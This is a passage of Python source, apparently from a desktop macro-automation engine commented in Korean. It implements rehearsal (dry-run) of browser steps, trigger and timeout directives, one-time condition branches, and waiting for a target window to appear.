            stand_in.update(target_kind="css", target_role=None,
                            target_value=f"css={selector} >> nth=0" if selector else "",
                            _display_target=selector)   # 상태줄에는 원래 선택자를 보인다
        return stand_in, None

    def _emit_browser_rehearsal(self, status, label, *, actual, detail="", hint="", target=""):
        """웹 단계 리허설 결과 한 줄. 글(message)은 혼자 읽어도 뜻이 통하게 쓰고, 화면이 나눠 그릴 수
        있게 같은 내용을 browser={...}로도 붙인다(저장하지 않는 리허설 중 정보)."""
        actual_name = self._REAL_BROWSER_NAMES.get(actual, actual)
        if status == "skipped":
            where = ""
        elif actual == "app":
            where = "실제 실행과 같은 RUNNIVE 브라우저에서 확인"
        else:
            where = f"대체 브라우저(RUNNIVE 브라우저)에서 확인 · 실제 실행은 {actual_name}에서 — 그 브라우저 자체는 확인하지 않았습니다"
        parts = [self.REHEARSAL_RESULT_LABELS[status], label, detail, hint, where]
        self._emit_dry_run("log", " · ".join(p for p in parts if p), browser={
            "status": status, "status_label": self.REHEARSAL_RESULT_LABELS[status],
            "rehearsal_browser": "app" if status != "skipped" else None,
            "actual_backend": actual, "actual_browser": actual_name,
            "same_browser": actual == "app", "label": label, "target": target,
            "detail": detail, "hint": hint, "where": where,
        })

    def _dry_run_browser_step(self, action, suffix=""):
        """🌐 웹 단계 하나를 리허설한다 - 결과는 네 가지 중 하나로 남긴다(REHEARSAL_RESULT_LABELS).

        사람이 시작한 리허설이면 **Ornel 브라우저에서** 설정한 만큼 실제로 해 본다:
          - "read_only"(기본): 이동·읽기·있는지 확인·기다리기는 실제로 하고(✅), 클릭·입력은 대상을
            찾아 **누를 자리를 페이지에 표시만** 한다(🟦). 사이트에 아무것도 보내지 않는다.
          - "all": 클릭·입력까지 실제로 한다. 가장 정확하지만 글이 올라가거나 결제가 눌릴 수 있다.
        실제 실행이 다른 브라우저(관리형 Edge·디버깅 브라우저)면 그 사실을 함께 적는다 - Ornel
        브라우저에서 확인됐다고 실제 브라우저까지 확인된 것은 아니다(로그인 상태·열린 탭도 다르다).
        읽어 온 값은 다른 리허설 값처럼 끝나면 원래대로 돌아간다(_remember_dry_run_variable_output)."""
        from backend.app_browser import READ_ONLY_OPS

        label = self._describe_browser_step(action) + suffix
        actual = action.get("backend") or "cdp"
        target = (action.get("url") if (action.get("op") == "goto") else
                  (action.get("target_value") if actual in ("managed", "app") else action.get("selector"))) or ""
        step, why = self._rehearsal_web_plan(action)
        if step is None:
            self._emit_browser_rehearsal("skipped", label, actual=actual, detail=why, target=target)
            return
        hint = ("실제 실행 때 열려 있을 페이지와 같은지 확인하세요" if actual != "app"
                else "실제 실행이면 여기서 실패합니다")
        op = step.get("op") or "click"
        mode = self.rehearsal_browser_mode if self.rehearsal_browser_mode in ("read_only", "all") else "read_only"
        if op == "wait_download" and mode != "all":
            self._emit_browser_rehearsal("skipped", label, actual=actual, target=target,
                                         detail="리허설은 받기 버튼을 실제로 누르지 않아 받을 파일이 없습니다 - 실제 실행에서 대기합니다")
            return
        if mode == "all" or op in READ_ONLY_OPS:
            try:
                self._browser_control(step)
            except MacroTriggerException:
                # "실패하면 매크로 정지" 단계다 - 결과를 남기고 실제 실행처럼 여기서 멈춘다.
                if self._last_browser_error:
                    self._emit_browser_rehearsal(
                        "failed", label, actual=actual, target=target, detail=self._rehearsal_error_text(),
                        hint=f"{hint} · '실패하면 매크로 정지' 액션이라 리허설도 여기서 정지합니다")
                raise
            if not self.is_running:
                return   # F10 등으로 멈췄다 - 실패가 아니다
            if self._last_browser_error:
                self._emit_browser_rehearsal("failed", label, actual=actual, target=target,
                                             detail=self._rehearsal_error_text(self._browser_timeout(step)),
                                             hint=hint)
                return
            done = {"click": "실제로 눌렀습니다", "fill": "실제로 입력했습니다"}.get(op, "RUNNIVE 브라우저에서 실제로 했습니다")
            self._emit_browser_rehearsal("verified", label, actual=actual, detail=done, target=target)
            var_name = str(step.get("var_name") or "").strip()
            if var_name and op in self.BROWSER_OPS_RETURN_VALUE:
                self._remember_dry_run_variable_output(var_name)
                shown = str(self.variables.get(var_name, ""))
                shown = shown_text(shown)
                self._emit_dry_run("log", f"📥 {var_name} = {shown}")
            return

        # 클릭·입력은 하지 않지만, 대상은 **실제 실행과 같은 제한 시간 동안** 같은 규칙으로 기다린다
        # (AppBrowser.highlight → ManagedBrowserRunner.preview). 늦게 뜨는 페이지에서 리허설만
        # 실패하지 않게 하려는 것이다. 정지하면 기다림도 바로 끝난다.
        timeout = self._browser_timeout(step)
        try:
            count = self._get_app_browser().highlight(
                target_kind=step.get("target_kind"),
                target_value=self._expand_placeholders(step.get("target_value") or "", label=label).strip(),
                target_role=step.get("target_role"), op=op, timeout=timeout,
                should_continue=self._this_run_check())
        except Exception as exc:
            count = None
            self._last_browser_error = str(exc) or type(exc).__name__
            self._last_browser_error_kind = type(exc).__name__
        if not self.is_running:
            return
        if count == 1:
            done = "대상을 찾았고 실제로 입력하지 않았습니다" if op == "fill" else "대상을 찾았고 실제로 누르지 않았습니다"
            self._emit_browser_rehearsal("simulated", label, actual=actual, detail=done, target=target)
        elif count == 0:
            self._emit_browser_rehearsal("failed", label, actual=actual, target=target,
                                         detail="대상을 페이지에서 찾지 못했습니다", hint=hint)
        elif count:
            self._emit_browser_rehearsal("failed", label, actual=actual, target=target,
                                         detail=f"맞는 대상이 {count}개입니다", hint=hint)
        else:
            self._emit_browser_rehearsal("failed", label, actual=actual, target=target,
                                         detail=self._rehearsal_error_text(timeout), hint=hint)

    def _this_run_check(self):
        """브라우저 일꾼에게 넘기는 "계속해도 되나?" - **이 실행이** 아직 도는가. 정지한 뒤 곧바로 다음
        실행을 시작해도, 앞 실행에서 넘어간 기다림은 이것으로 멈춘다(브라우저 일꾼은 하나라서, 되살아난
        기다림이 끝날 때까지 다음 실행의 첫 단계가 줄을 섰다 - 실측 29.5초)."""
        generation = self._run_generation

        def may_continue():
            # **일시정지 중이면 재개될 때까지 붙잡는다**(라운드 7). 예전엔 정지만 봐서, 대상을 기다리던 웹 단계가
            # 일시정지 중에 대상이 뜨자 그대로 눌렀다. 붙잡힌 시간은 브라우저 쪽이 제한 시간에 더한다.
            if self._run_generation == generation:
                self._wait_while_paused()
            return self.is_running and self._run_generation == generation
        return may_continue

    def _browser_timeout(self, action):
        """웹 단계의 제한 시간(초). 실제 실행과 리허설이 같은 값을 쓴다."""
        return self._positive_or_default(action.get("timeout", 10.0), 10.0) * \
            unit_to_seconds_multiplier(action.get("timeout_unit", "s"))

    def _rehearsal_error_text(self, timeout=None):
        """리허설 결과 줄에 쓸 실패 까닭. Playwright 오류문("Locator.wait_for: Timeout 2000ms exceeded.
        Call log: ...")은 사용자에게 뜻이 없으므로 쉬운 말로 바꾸고, 나머지는 첫 줄만 짧게 남긴다.
        이미 쉬운 말인 것("'검색'이(가) 10초 안에 나타나지 않았습니다.")은 그대로 쓴다."""
        import re
        text = str(self._last_browser_error or "")
        if re.search(r"Timeout \d+ms exceeded", text):
            within = f"제한 시간({timeout:g}초)" if timeout else "제한 시간"
            return f"{within} 안에 대상이 나타나지 않았거나 누를 수 있는 상태가 되지 않았습니다"
        if "Timeout" in (getattr(self, "_last_browser_error_kind", "") or "") and not text.isascii():
            return text.splitlines()[0].strip()
        if "Timeout" in (getattr(self, "_last_browser_error_kind", "") or ""):
            return "제한 시간 안에 대상을 페이지에서 찾지 못했습니다"
        network = re.search(r"net::(ERR_[A-Z_]+)", text)
        if network:
            return f"페이지를 열지 못했습니다 ({network.group(1)})"
        first = re.sub(r"^\w+(\.\w+)+: ", "", text.splitlines()[0] if text else "").strip()
        return shown_text(first) or "알 수 없는 오류가 났습니다"

    _NOT_IN_REHEARSAL = " (리허설에서는 실행하지 않습니다)"

    def _describe_browser_step(self, action):
        """웹 단계의 이름표("🌐 브라우저 클릭: 검색 — 이름"). 리허설 결과 줄이 따로 까닭을 말하므로
        _describe_action_for_dry_run의 "(리허설에서는 실행하지 않습니다)"는 뺀다."""
        return self._describe_action_for_dry_run(action).replace(self._NOT_IN_REHEARSAL, "")

    def _dry_run_ask_condition(self, cond, note=""):
        """Blocks the macro thread (a daemon thread - this never touches the FastAPI event loop)
        until the frontend answers via POST /api/engine/dry_run_answer. Returns True/False, or None
        if the run was stopped while the question was pending."""
        self.dry_run_answer = None
        # 전체 반복의 둘째 바퀴부터는 같은 질문이 또 나온다 - 되풀이인지 몰랐다(2026-11-09 처음 쓰는 사람 시험 r3a#34).
        lap = getattr(self, "current_global_run_count", 0) or 0
        prefix = f"[전체 반복 {lap + 1}회차] " if isinstance(lap, int) and lap > 0 else ""
        round_now = getattr(self, "_dry_run_last_round", "")
        if round_now:
            prefix += f"[{round_now}] "
        if not note and cond.get("cond_type") == "time":
            # '예 (맞다고 가정)'이 시각에는 무슨 뜻인지 바로 안 들어왔고, 무한 반복이라 끝나지 않아 당황했다(2026-11-22 12차 b).
            note = ("예 = 지정한 시각이 됐다고 가정하고 다음으로 진행합니다 · 아니오 = 아직 지정한 시각이 아니라고 가정합니다."
                    + (" 한 회차를 모두 확인했으면 ■ 정지를 누르세요." if prefix else ""))
        self._emit_dry_run("question", prefix + self._describe_condition_for_dry_run(cond) + (f"\n{note}" if note else ""))
        while self.dry_run_answer is None and self.is_running and self.dry_run:
            time.sleep(0.1)
        answer, self.dry_run_answer = self.dry_run_answer, None
        if not (self.is_running and self.dry_run):
            return None
        return bool(answer)

    def _dry_run_fixed_value(self, output, value):
        """리허설에서 굳힌 답을 답 변수에 넣는다(리허설이 끝나면 원래 값으로 돌아간다)."""
        into = output.get("into")
        if not into:
            return
        self.variables[into] = judgment.stored_value(output, value)
        self._mark_variable_changed(into)
        self._remember_dry_run_variable_output(into)
        self._emit_dry_run("log", f"📌 고정한 답: ${{{into}}} ← {judgment.answer_label(output, value)}")

    def _dry_run_judgment_value(self, cond):
        """리허설에서 숫자·글자·고르기 판단을 '답했다'고 가정할 때, 답을 담는 변수에 그럴듯한 값을 넣는다.
        예전엔 변수가 비거나 옛 값 그대로라, 그 값으로 갈라지는 뒤 단계를 리허설로 볼 수 없었다.
        고르기는 첫 후보, 숫자는 최솟값(없으면 0), 글자는 '(리허설 값)'. 리허설이 끝나면 원래 값으로 돌아간다."""
        try:
            output = judgment.normalize_output(cond.get("agent_output"))
        except judgment.JudgmentSpecError:
            return
        into = output.get("into")
        if not into or output.get("type") == "boolean":
            return
        if output["type"] == "choice":
            options, _problem = self._judgment_options(output)
            value = (options or output.get("options") or [""])[0]
        elif output["type"] == "number":
            value = output.get("min", 0.0)
        else:
            value = "(리허설 값)"
        self.variables[into] = judgment.stored_value(output, value)
        self._mark_variable_changed(into)
        self._remember_dry_run_variable_output(into)
        self._emit_dry_run("log", f"🧪 판단 답(가정): ${{{into}}} ← {judgment.answer_label(output, value)}")

    def _dry_run_check_trigger(self, cond, cfg, seq_tasks_key="sequence_tasks", after_seq_key="after_sequence", has_target=False):
        """Dry-run replacement for the real screenshot/OCR polling loops in _execute_trigger_block
        and _execute_sequence_trigger. Variable conditions need no screen capture, so they're
        evaluated for real immediately; image/text conditions ask the user once and apply that
        answer as if it were the detection result - reusing _apply_trigger_directive so every
        after_trigger/not_detected_action directive (restart/stop/change_order/variable_edit/
        sequence/...) runs through the exact same code as a real run."""
        fixed = self._fixed_judgment(cond) if cond.get("cond_type") == "agent" else None
        try:
            wait = float(cfg.get("timeout") or 0)
        except (TypeError, ValueError):
            wait = math.nan
        # 최대 대기 0은 맞을 때까지 계속 대기한다 - '시간이 지나면'의 동작은 실제로 실행되지 않는다. AI 판단의 '아니오'는 답이라 다르다.
        endless = wait == 0 and not cfg.get("check_once") and cond.get("cond_type") != "agent"
        endless_hint = ("최대 대기가 0이라 조건이 맞을 때까지 계속 대기하는 항목입니다 — 예 = 조건이 맞았다고 가정합니다 · "
                        "아니오 = 끝까지 맞지 않았다고 가정하고 리허설을 종료합니다.")

        def with_hint(question):
            return "\n".join([question, endless_hint] if endless else [question])
        if cond.get("cond_type") == "variable":
            var_name = str(cond.get("var_name") or "")
            if var_name and var_name in (getattr(self, "_rehearsal_unfilled", None) or ()):
                # 이 변수는 리허설이 실제로 하지 않은 단계(화면 읽기·변수에 값 저장·파일 세기·명령)가 채운다. 예전엔 옛 값으로
                # 혼자 한쪽 길을 골라, '파일이 있는 날'을 리허설로 볼 방법이 없었다(r3a#34). 이미지·글자 조건처럼 묻는다.
                found, value = self._runtime_lookup(var_name)
                shown = self.format_variable_value(value) if found else "없음"
                detected = self._dry_run_ask_condition(
                    cond, note=with_hint(f"변수 '{var_name}'은(는) 리허설이 건너뛴 액션이 채웁니다(현재 값: {shown}). "
                               f"실제 실행에서 이 조건이 맞는다고 가정할까요?"))
                if detected is None:
                    return
            else:
                detected = self._evaluate_single_condition(cond, None, "")
                mode = (cfg.get("trigger_mode") if has_target else None) or cond.get("trigger_mode", "always")
                if mode == "disappear" and cfg.get("check_once"):
                    detected = not detected          # 한 번만 확인하면 지금 맞지 않을 때가 '맞음'이다(_run_check_once_branch)
                elif mode == "disappear" and detected:
                    # 대기하는 트리거는 맞다가 맞지 않게 될 때만 감지한다(처음부터 맞지 않으면 시간이 지난다). 대기하는 동안
                    # 변수가 바뀔지는 리허설이 알 수 없어 묻는다.
                    detected = self._dry_run_ask_condition(
                        cond, note=with_hint(
                            "감지 기준이 '사라질 때'이고 지금은 조건이 맞습니다. 대기하는 동안 맞지 않게 됐다고 가정할까요?"))
                    if detected is None:
                        return
        elif fixed is not None:
            # 📌 굳힌 답은 리허설에서도 묻지 않고 그 답으로 간다 - 실제 실행과 같은 길을 보여 준다.
            output, value, problem = fixed
            if problem:
                self._emit_dry_run("log", f"⚠️ {problem} (실제 실행이면 여기서 정지합니다)")
                self.is_running = False
                return
            detected = bool(value) if output.get("type", "boolean") == "boolean" else True
        else:
            # 예·아니오가 무엇을 가정하는지 쓴다 - 최대 30초 기다리는 줄인데 '아니오'가 "30초 지나도 안 보였다"인지 짐작해야 했다(18차 a).
            if cond.get("cond_type") == "time" and endless:
                hint = ("예 = 지정한 시각이 됐다고 가정하고 다음으로 진행합니다 · "
                        "아니오 = 리허설을 종료합니다(실제 실행에서는 지정한 시각까지 계속 대기합니다).")
            elif cond.get("cond_type") == "time":    # 시간 조건은 _dry_run_ask_condition이 따로 말한다
                hint = ""
            elif cfg.get("check_once"):
                hint = "지금 한 번 확인합니다 — 예 = 맞는다고 가정합니다 · 아니오 = 아니라고 가정합니다."
            elif wait > 0:
                unit = {"ms": "밀리초", "s": "초", "m": "분", "h": "시간"}.get(cfg.get("timeout_unit") or "s", "초")
                hint = (f"최대 {wait:g}{unit} 대기하는 항목입니다 — 예 = 시간 안에 조건이 맞았다고 가정합니다 · "
                        f"아니오 = 끝까지({wait:g}{unit}) 맞지 않았다고 가정합니다(시간이 지나면 실행할 동작으로).")
            else:
                hint = endless_hint if endless else ""
            detected = self._dry_run_ask_condition(cond, note=hint)
            if detected is None:
                return  # run was stopped while the question was pending

        label = self._describe_condition_for_dry_run(cond)
        if detected:
            self._emit_dry_run("log", f"🎯 조건 감지됨(가정): {label}")
            if fixed is not None:
                self._dry_run_fixed_value(*fixed[:2])
            elif cond.get("cond_type") == "agent":
                self._dry_run_judgment_value(cond)
            if has_target:
                self._execute_trigger_target(cfg)
            self._apply_trigger_directive(cfg, cfg.get("after_trigger", "resume"))
        else:
            self._emit_dry_run("log", f"🎯 조건 미감지(가정): {label}")
            if endless:
                self._emit_dry_run("log", "실제 실행에서는 조건이 맞을 때까지 계속 대기합니다. 리허설을 종료합니다.")
                self.is_running = False
                return
            nd_action = cfg.get("not_detected_action", "skip")
            if nd_action != "skip":
                self._apply_trigger_directive(cfg, nd_action, seq_tasks_key=seq_tasks_key, after_seq_key=after_seq_key)

    def _normalize_change_order_directive(self, cfg):
        raw_order = cfg.get("new_order", "1")
        if not isinstance(raw_order, str):
            self._warn_step(
                "실행 순서 변경 값이 잘못됐습니다",
                ValueError(bad_value_note(raw_order)),
                once_key="change_order_badorder_type")
            return None

        order = []
        for part in (x.strip() for x in raw_order.split('-')):
            if not part:
                continue
            try:
                idx = int(part) - 1
            except (TypeError, ValueError, OverflowError):
                continue
            if 0 <= idx < len(self.cycles):
                order.append(idx + 1)
        if not order:
            self._warn_step(
                "실행 순서 변경 값에 유효한 사이클이 없습니다",
                ValueError(raw_order),
                once_key=f"change_order_empty_{raw_order}")
            return None

        mode = cfg.get("change_order_loop_mode", "infinite")
        if mode not in ("infinite", "count", "duration"):
            self._warn_step(
                "실행 순서 변경의 반복 방식이 잘못됐습니다",
                ValueError(str(mode)),
                once_key=f"change_order_badmode_{mode}")
            return None

        loop_val = 0.0
        if mode in ("count", "duration"):
            raw_value = cfg.get("change_order_loop_val", 0)
            try:
                loop_val = float(raw_value)
            except (TypeError, ValueError, OverflowError):
                loop_val = math.nan
            if not math.isfinite(loop_val):
                self._warn_step(
                    "실행 순서 변경의 반복 값이 잘못됐습니다",
                    ValueError(str(raw_value)),
                    once_key=f"change_order_badvalue_{raw_value}")
                return None

        return "-".join(str(value) for value in order), mode, loop_val

    def _apply_trigger_directive(self, cfg, directive, seq_tasks_key="sequence_tasks", after_seq_key="after_sequence",
                                 by_timeout=False):
        """Shared after_trigger/not_detected_action handling for cycle-internal trigger blocks
        (_execute_trigger_block). Mirrors _check_and_handle_trigger's option set (resume/stop/
        restart/change_order/variable_edit/sequence) so cycle-internal triggers and global
        triggers support the same directives - see ROADMAP.md P1-1.

        Control-flow directives (stop/restart/change_order/break_cycle) raise - the caller's
        while-loop naturally ends because the exception propagates out. Anything else (resume,
        variable_edit, stop_after_action/cycle, or a sequence whose after_sequence is "resume")
        returns normally and the caller is expected to break out of its polling loop itself.
        """
        if directive not in TRIGGER_DIRECTIVES_WITH_SKIP:
            # **조용히 넘어가면 안 된다.** 목록에 없는 값은 아래 분기를 전부 지나쳐
            # "계속 진행"으로 떨어진다. 사용자는 "정지"를 걸어뒀다고 믿는데 매크로는
            # 계속 클릭을 뿌린다 - 멈춰야 할 때 안 멈추는 쪽의 실패다.
            #
            # 어떻게 들어오나: 손으로 고친 저장 파일, 예전 버전에서 쓰던 이름.
            # .ams 파서와 API는 이미 막고 있지만, 앱이 실제로 읽고 쓰는 .json을
            # 불러올 때는 아무도 안 본다.
            #
            # 무엇을 할지는 알 수 없으니 예전처럼 "계속 진행"으로 두되, 말은 한다 -
            # 형제인 반복 방식과 대기 방식이 이미 그렇게 하고 있다.
            self._warn_step(
                f"트리거 동작 '{directive}'을(를) 알 수 없어 무시하고 계속 진행합니다"
                f" (사용할 수 있는 값: {', '.join(TRIGGER_DIRECTIVES_WITH_SKIP)})",
                ValueError(bad_value_note(directive)),
                once_key=f"trigger_directive:{directive!r}")
            return

        if directive == "stop":
            if not by_timeout:
                self.stop_note = ""     # 앞에서 '시간이 지나 이 사이클까지 하고 정지'를 정했어도 실제로 멈춘 까닭은 이것이다
            self.is_running = False
            raise MacroTriggerException()
        elif directive == "restart":
            raise RestartException()
        elif directive == "change_order":
            normalized = self._normalize_change_order_directive(cfg)
            if normalized is not None:
                raise ChangeOrderException(*normalized)
        elif directive == "stop_after_action":
            self.pending_stop_level = "action"
        elif directive == "stop_after_cycle":
            self.pending_stop_level = "cycle"
        elif directive == "break_cycle":
            if self._active_cycle_depth <= 0:
                # 전체 실행의 대기 트리거나 사이클 사이에 걸린 배경 트리거 - 끊을 사이클이 없다.
                # 더 센 효과(매크로 정지)로 바꾸지 않고 건너뛴다. 새로 저장하는 것은 화면·서버가 막는다.
                self._warn_step(
                    "'이 사이클 중단': 지금 실행 중인 사이클이 없어 이 효과를 건너뜁니다",
                    ValueError("전체 실행의 대기 트리거나 사이클 사이에서 걸렸습니다"),
                    once_key="break_cycle_no_active_cycle")
                return
            raise CycleBreakException()
        elif directive == "sequence":
            self._execute_sequence_tasks(cfg.get(seq_tasks_key) or [])
            after_seq = cfg.get(after_seq_key, "resume")
            if after_seq == "stop":
                self.is_running = False
                raise MacroTriggerException()
            elif after_seq == "restart":
                raise RestartException()
            elif after_seq == "break_cycle":
                # '알림 보내고 → 이 사이클 빠져나가기'를 트리거 하나로(2026-11-08 처음 쓰는 사람 시험: 예전엔 같은 조건의
                # 트리거를 두 개 겹쳐야 했다). 끊을 사이클이 없으면(전체 실행의 트리거) 건너뛴다 - break_cycle 효과와 같다.
                if self._active_cycle_depth > 0:
                    raise CycleBreakException()
                self._warn_step(
                    "'이 사이클 중단': 지금 실행 중인 사이클이 없어 이 효과를 건너뜁니다",
                    ValueError("전체 실행의 트리거에서 걸렸습니다"), once_key="after_seq_break_no_cycle")
            # "resume" -> fall through, nothing more to do
        elif directive == "variable_edit":
            self._apply_var_edit(cfg)
        # "resume"/"skip" -> fall through, nothing to do

    STOP_BY_TIMEOUT = "대기 시간 초과"
    stop_note = ""                      # 실행을 시작하지 않은 엔진에서도 읽는다(start_macro가 실행마다 비운다)

    def _apply_timeout_directive(self, cond, cfg, trigger_mode, timeout,
                                 seq_tasks_key="sequence_tasks", after_seq_key="after_sequence"):
        """조건을 기다리다 시간이 지났다: 정해 둔 동작을 하고, 넘어갔거나 정지했으면 그 사실을 남긴다.

        예전엔 '시간이 지나면 정지'로 200행 중 40행에서 멈춘 실행도 '끝까지 실행됨'으로 적히고 알림이 없었다. 일부러
        그렇게 끝나게 짠 매크로도 있으므로 실패로 적지는 않는다 - 무엇을 얼마나 기다리다 정지했는지만 적는다.
        기다리지 않고 한 번만 확인하는 조건 분기와 AI 판단의 '아니오'는 정해 둔 갈래를 고른 것이라 여기로 오지 않는다."""
        then = cfg.get("not_detected_action", "skip")
        name = (cond or {}).get("name") or "조건"
        if then == "skip":
            self._note_run_issue(
                "skip", "wait_timeout",
                f"'{name}'을(를) {timeout:g}초 대기했지만 "
                f"{'사라지지' if trigger_mode == 'disappear' else '나타나지'} 않아 넘어갔습니다",
                action=cfg)
            return
        if then in ("stop", "stop_after_action", "stop_after_cycle") or (
                then == "sequence" and cfg.get(after_seq_key, "resume") == "stop"):
            self.stop_note = f"'{name}' 조건을 {timeout:g}초 기다리다 시간이 지나 정지했습니다"
        try:
            self._apply_trigger_directive(cfg, then, seq_tasks_key=seq_tasks_key, after_seq_key=after_seq_key,
                                          by_timeout=True)
        except (RestartException, ChangeOrderException, CycleBreakException):
            self.stop_note = ""         # 이어서 실행할 작업 안의 다른 트리거가 길을 바꿔 정지하지 않는다
            raise

    def _execute_trigger_block(self, trigger_act):
        raw_idx = trigger_act.get("cond_index")
        c_idx = self._reference_index(raw_idx, len(self.conditions))
        if c_idx is None:
            self._warn_step(
                "사이클 트리거의 조건 번호가 잘못됐습니다",
                ValueError(str(raw_idx)),
                once_key=f"cycle_trigger_badcondition_{raw_idx}")
            return

        cond = self.conditions[c_idx]

        if self.dry_run:
            self._dry_run_check_trigger(
                cond, trigger_act,
                seq_tasks_key="nd_sequence_tasks", after_seq_key="nd_after_sequence",
                has_target=False
            )
            return

        if trigger_act.get("check_once") and cond.get("cond_type") != "agent":
            self._run_check_once_branch(cond, trigger_act)
            return

        timeout = self._trigger_timeout_seconds(
            trigger_act,
            "사이클 트리거의 시간 제한이 잘못됐습니다",
            f"cycle_trigger_badtimeout_{c_idx}")
        if timeout is None:
            return
        if cond.get("cond_type") == "agent":
            self._execute_agent_checkpoint_trigger(
                cond, trigger_act, seq_tasks_key="nd_sequence_tasks",
                after_seq_key="nd_after_sequence", timeout=timeout,
            )
            return
        # trigger_mode ("always"/"appear"/"disappear") lives on the condition itself, same as
        # for global-sequence triggers (_execute_sequence_trigger) - previously this loop ignored
        # it entirely and always fired the instant is_detected was true, so setting a condition to
        # "appear"/"disappear" had zero effect on a cycle-internal trigger (only worked for global
        # sequence triggers). Fixed to share the same prev_detected edge-detection logic.
        trigger_mode = cond.get("trigger_mode", "always")
        start_time = self._now()
        prev_detected = False

        with self._timer_resolution_for_wait() as boost:
            while self.is_running:
                self._check_global_duration()

                # 캡처와 전체화면 OCR은 _capture_for_conditions가 담당한다(세 폴링 루프 공용).
                # 그 안의 perform_ocr는 이 파일 모듈 스코프에 있다 - 예전에 여기서
                # `from core_utils import perform_ocr`를 하고 있었는데 그런 모듈이 프로젝트에
                # 없어서, 검색 범위 없는 텍스트 조건은 실제로 매칭되는 순간 ModuleNotFoundError로
                # 죽었다(ROADMAP.md P1-1).
                needs_screenshot = cond.get("cond_type", "image") in ["image", "text"]
                needs_ocr_full = condition_needs_full_ocr(cond)
                screenshot_pil, screen_text_full, screen_origin = self._capture_for_conditions(
                    needs_screenshot, needs_ocr_full)

                is_detected = self._evaluate_single_condition(cond, screenshot_pil, screen_text_full, screen_origin)

                should_trigger = False
                if trigger_mode == "always" and is_detected:
                    should_trigger = True
                elif trigger_mode == "appear" and is_detected and not prev_detected:
                    should_trigger = True
                elif trigger_mode == "disappear" and not is_detected and prev_detected:
                    should_trigger = True
                prev_detected = is_detected

                if should_trigger:
                    # Trigger activated! Execute after_trigger logic, then move on to the next action.
                    self._fire_trigger_alert(trigger_act, cond=cond)
                    self._apply_trigger_directive(trigger_act, trigger_act.get("after_trigger", "resume"))
                    break

                if timeout > 0 and (self._now() - start_time) >= timeout:
                    self._apply_timeout_directive(
                        cond, trigger_act, trigger_mode, timeout,
                        seq_tasks_key="nd_sequence_tasks", after_seq_key="nd_after_sequence")
                    break

                self._wait_poll_sleep(cond, boost, start_time + timeout if timeout > 0 else None)

    def _run_check_once_branch(self, cond, trigger_act):
        """🔀 조건 분기 - 기다리지 않고 **지금 한 번만** 확인해, 맞으면 '맞으면' 동작, 아니면 '아니면' 동작(2026-11-08 처음 쓰는
        사람 시험: '링크가 있으면 누르고, 없으면 알림'을 만들려고 짧은 대기·시간 초과·트리거 두 개를 엮어야 했다).
        '사라질 때' 조건은 지금 안 보이면 맞은 것이다. AI 판단 조건은 묻는 시간이 있어 기다리는 트리거로 돈다.
        리허설은 원래도 한 번 묻고 갈라진다(_dry_run_check_trigger)."""
        needs_screenshot = cond.get("cond_type", "image") in ["image", "text"]
        needs_ocr_full = condition_needs_full_ocr(cond)
        screenshot_pil, screen_text_full, screen_origin = self._capture_for_conditions(needs_screenshot, needs_ocr_full)
        is_detected = self._evaluate_single_condition(cond, screenshot_pil, screen_text_full, screen_origin)
        hit = (not is_detected) if cond.get("trigger_mode") == "disappear" else bool(is_detected)
        if self.update_status:
            self.update_status(f"🔀 '{cond.get('name') or '조건'}' 확인: {'맞음' if hit else '아님'}")
        if hit:
            self._fire_trigger_alert(trigger_act, cond=cond)
            self._apply_trigger_directive(trigger_act, trigger_act.get("after_trigger", "resume"))
            return
        nd_action = trigger_act.get("not_detected_action", "skip")
        if nd_action != "skip":
            self._apply_trigger_directive(
                trigger_act, nd_action, seq_tasks_key="nd_sequence_tasks", after_seq_key="nd_after_sequence")

    def _dry_run_note_window_binding(self, cycle, wb):
        """리허설 기록: 이 사이클은 어느 창 안에서 하는지, 실제 실행은 그 창이 없으면 어떻게 되는지, 지금은 있는지.
        예전엔 창 확인이 기록에 전혀 안 나와 '메모장이 안 뜨면 멈춤'을 리허설로 점검할 수 없었다(r3b#23).
        창을 보기만 한다(앞으로 가져오거나 옮기지 않는다). 같은 사이클은 한 번만 말한다."""
        title = str(wb.get("title_pattern") or "")
        noted = self.__dict__.setdefault("_rehearsal_binding_noted", set())
        key = (cycle.get("name"), title, str(wb.get("process_name") or ""))
        if key in noted:
            return
        noted.add(key)
        try:
            count = len(windows_matching_binding(wb))
        except Exception:
            count = None
        wait = float(BIND_WINDOW_WAIT_SECONDS or 0)
        if count is None:
            now = "지정한 창이 있는지 확인하지 못했습니다"
        elif count == 0 and getattr(self, "_rehearsal_launched", False):
            # 앞 줄에서 프로그램을 여는 매크로면 리허설에선 창이 없는 게 당연하다 - 경고처럼 읽혔다(2026-11-23 18차 b).
            now = (f"✅ 앞에서 프로그램을 여니 실제 실행에서는 그때 생깁니다(지금은 리허설이라 열지 않아 없음 — "
                   f"실제로 {wait:g}초 대기해도 표시되지 않으면 정지)")
        elif count == 0:
            now = f"⚠️ 현재 지정한 창이 없습니다 — 실제 실행이면 {wait:g}초 대기한 뒤에도 없을 때 정지합니다"
        elif count == 1:
            now = "현재 지정한 창이 있습니다"
        else:
            now = f"지금 맞는 창이 {count}개입니다 — 실제 실행은 맨 앞 창을 사용하고 알립니다"
        self._emit_dry_run("log", f"🪟 사이클 '{cycle.get('name', '')}': '{title}' 창 안에서 실행 — {now} (리허설은 창을 변경하지 않습니다)")

    def _wait_for_bound_window(self, wb):
        """묶은 창이 아직 없으면 **잠깐 기다린다**(최대 BIND_WINDOW_WAIT_SECONDS초). 앞 사이클에서 프로그램을
        켰는데 느린 PC에서 창이 늦게 뜨면, 예전엔 그 순간 '창을 찾을 수 없습니다'로 멈췄다 - 프로그램 실행은
        창을 기다리지 않고, 도움말이 권하던 '창이 뜰 때까지' 조건은 없었다. 정지 키·일시정지·백그라운드 감시는
        그대로 먹는다(_interruptible_poll_sleep). 끝내 없으면 빈 목록 - 그다음은 예전처럼 멈춘다."""
        wait = float(BIND_WINDOW_WAIT_SECONDS or 0)
        if wait <= 0:
            return []
        if self.update_status:
            self.update_status(f"🪟 '{wb.get('title_pattern', '')}' 창이 표시되기를 기다립니다(최대 {wait:g}초)")
        # 일시정지한 동안은 세지 않는다(_now) - 예전엔 창이 뜨길 기다리다 멈췄다 재개하면 남은 시간을 버리고 멈췄다.
        deadline = self._now() + wait
        while self.is_running and self._now() < deadline:
            self._interruptible_poll_sleep(BIND_WINDOW_POLL_SECONDS)
            found = windows_matching_binding(wb)
            if found:
                return found
        return []

    def _scale_template(self, template, item):
        """그림을 잡은 화면 배율과 지금 화면 배율이 다르면 그만큼 크기를 맞춘다(3차 점검 F6). 100%에서 잡은 그림을
